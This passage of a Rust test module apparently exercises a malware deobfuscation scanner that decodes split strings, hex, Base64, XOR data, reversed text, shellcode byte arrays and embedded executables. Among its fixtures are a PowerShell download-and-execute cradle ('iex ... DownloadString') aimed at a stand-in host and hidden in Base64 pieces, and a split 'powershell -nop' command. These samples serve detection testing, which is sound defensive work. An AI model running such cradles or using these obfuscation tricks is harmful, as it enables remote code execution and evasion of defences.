        assert_eq!(split.decoded[0].text, "http://example.test/split/x");

        // Pieces that show nothing more when they are joined are left alone
        let plain =
            unpacked("MsgBox \"Hello, \" & \"world. \" & \"See you soon.\"\r\ny = 'a' + 'b'\r\n");
        assert!(plain.decoded.is_empty() && plain.indicators.is_empty());
        let shown = unpacked("x = \"see http://example.test/open \" & \"for more\"\r\n");
        assert!(shown.decoded.is_empty());
        // A command that is cut in two shows when it is joined
        let cut = unpacked("x = \"power\" & \"shell -nop \" & \"-c calc\"\r\n");
        assert_eq!(chains(&cut), ["joined text"]);
        assert!(ids(&cut).contains(&"script_runs_program"));
    }

    #[test]
    fn hex_digits_byte_values_and_text_under_a_key_are_unpacked() {
        let hex: String = b"the address is http://example.test/hex here"
            .iter()
            .map(|byte| format!("{byte:02X}"))
            .collect();
        let features = unpacked(&format!("data {hex} end"));
        assert_eq!(chains(&features), ["hex"]);
        assert!(features.text.contains("http://example.test/hex"));

        let mut hidden = vec![0x01, 0xff, 0x80, 0x90, 0xfe, 0x03];
        hidden.extend(b"GET http://example.test/key HTTP/1.1 and so on, with more text after it");
        hidden.extend([0x00, 0x81, 0x9f, 0xa0, 0x07, 0xe0, 0xe1, 0xf0, 0xf1, 0x02]);
        let features = unpacked(&base64(&shellcode::xored(&hidden, 35)));
        assert_eq!(ids(&features), ["packed_text"]);
        assert!(features.indicators[0].evidence[0].starts_with("Base64 > XOR 0x23: "));
        assert!(features.text.contains("http://example.test/key"));
        assert_eq!(features.embedded.len(), 1);

        // Bytes of machine code that are written as numbers
        let mut code = vec![0x90u8; 32];
        code.extend([0xe8, 0, 0, 0, 0, 0x5b, 0x64, 0xa1, 0x30, 0, 0, 0, 0xc3]);
        let written: Vec<String> = code.iter().map(|byte| format!("0x{byte:02x}")).collect();
        let features = unpacked(&format!("[Byte[]] $b = {}", written.join(",")));
        assert_eq!(ids(&features), ["shellcode"]);
        assert_eq!(features.embedded[0].name, "unpacked data (byte values)");
    }

    #[test]
    fn a_file_in_base64_is_taken_out() {
        let mut program = b"MZ\x90\x00".to_vec();
        program.extend((0..600u32).map(|number| (number * 7 % 251) as u8));
        let features = unpacked(&format!("var d = \"{}\";", base64(&program)));
        assert_eq!(ids(&features), ["packed_file", "embedded_program"]);
        assert_eq!(features.embedded[0].kind, "Windows program");
        assert_eq!(features.embedded[0].size, program.len() as u64);
    }

    #[test]
    fn what_is_not_packed_text_is_left_alone() {
        let noise: Vec<u8> = (0..3000u32)
            .map(|number| (number.wrapping_mul(2654435761u32) >> 13) as u8)
            .collect();
        let text = format!(
            "A long word: InternationalizationAndLocalizationSupport\n\
             A number: 123456789012345678901234567890123456\n\
             A hash: 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08\n\
             A picture: {}\n\
             A link: https://example.test/t/{}\n",
            base64(&noise),
            base64(b"this text is part of an address and is not looked at")
        );
        let features = unpacked(&text);
        assert!(features.decoded.is_empty(), "{:?}", features.decoded);
        assert!(features.indicators.is_empty() && features.embedded.is_empty());
        assert_eq!(features.text, text);
    }

    #[test]
    fn base64_over_several_lines_and_backwards_addresses_are_read() {
        let packed = base64(b"line after line, the text goes on until it ends at http://example.test/lines, and then some more");
        let lines: Vec<&str> = packed
            .as_bytes()
            .chunks(40)
            .map(|line| std::str::from_utf8(line).unwrap())
            .collect();
        let features = unpacked(&format!("start\r\n{}\r\n", lines.join("\r\n")));
        assert_eq!(chains(&features), ["Base64"]);
        assert!(features.text.contains("http://example.test/lines"));

        let features = unpacked("u = StrReverse(\"txt.a/tset.elpmaxe//:ptth\")");
        assert_eq!(chains(&features), ["reversed text"]);
        assert_eq!(features.decoded[0].text, "http://example.test/a.txt");
    }

    #[test]
    fn what_a_script_builds_from_its_constants_is_searched() {
        let features =
            unpacked("a = \"htt\"\nb = \"p://one.exam\"\nc = a & b & \"ple.test/a.bin\"");
        assert_eq!(chains(&features), ["resolved text"]);
        assert_eq!(ids(&features), ["packed_text", "hidden_url"]);
        assert!(features.text.contains("http://one.example.test/a.bin"));

        // What comes out is unpacked further
        let command = "iex (New-Object Net.WebClient).DownloadString('http://one.example.test/a')";
        let packed = base64(command.as_bytes());
        // In pieces that are too short to be unpacked alone
        let mut script = "$a = ''\n".to_string();
        for piece in packed.as_bytes().chunks(16) {
            script += &format!("$a = $a + '{}'\n", String::from_utf8_lossy(piece));
        }
        let features = unpacked(&script);
        assert!(chains(&features)
            .iter()
            .any(|chain| chain.ends_with("> Base64")));
        assert!(ids(&features).contains(&"script_downloads"));
    }

    #[test]
    fn an_address_that_is_joined_in_plain_sight_is_not_hidden() {
        // As pages load the scripts of other sites
        let page = "var s = ('https:' == document.location.protocol ? 'https://ssl' : 'http://www') + '.site.example/a.js';";
        assert!(joined_in_plain_sight(page, "http://www.site.example/a.js"));
        let page = "var s = (secure ? 'https:' : 'http:') + '//cdn.site.example/tag/a.js';";
        assert!(joined_in_plain_sight(
            page,
            "https://cdn.site.example/tag/a.js"
        ));
        // A scheme that is cut in two, or a host that is cut, hides the address
        let page = "var s = 'ht' + 'tp://site.example/a.js';";
        assert!(!joined_in_plain_sight(page, "http://site.example/a.js"));
        let page = "var s = 'http://si' + 'te.example/a.js';";
        assert!(!joined_in_plain_sight(page, "http://site.example/a.js"));

        assert!(names_a_format("http://www.w3.org/2000/svg"));
        assert!(!names_a_format("http://www.w3.org.site.example/2000/svg"));
    }

    #[test]
    fn ordinary_scripts_that_join_paths_hide_nothing() {
        // The host is named in the file: the address is listed and is no indicator
        let features = unpacked(
            "$base = \"https://one.example.test/download/B/1/7/B1783FE9/ENU/x64\"\nGet -Url \"${base}/SharedManagementObjects.msi\"\n$p = \"$PSScriptRoot\" + '/PSCompatibilityCollector/PSCompatibilityCollector2.psm1'",
        );
        assert_eq!(ids(&features), Vec::<&str>::new());
        assert!(features.text.contains(
            "https://one.example.test/download/B/1/7/B1783FE9/ENU/x64/SharedManagementObjects.msi"
        ));
    }
}
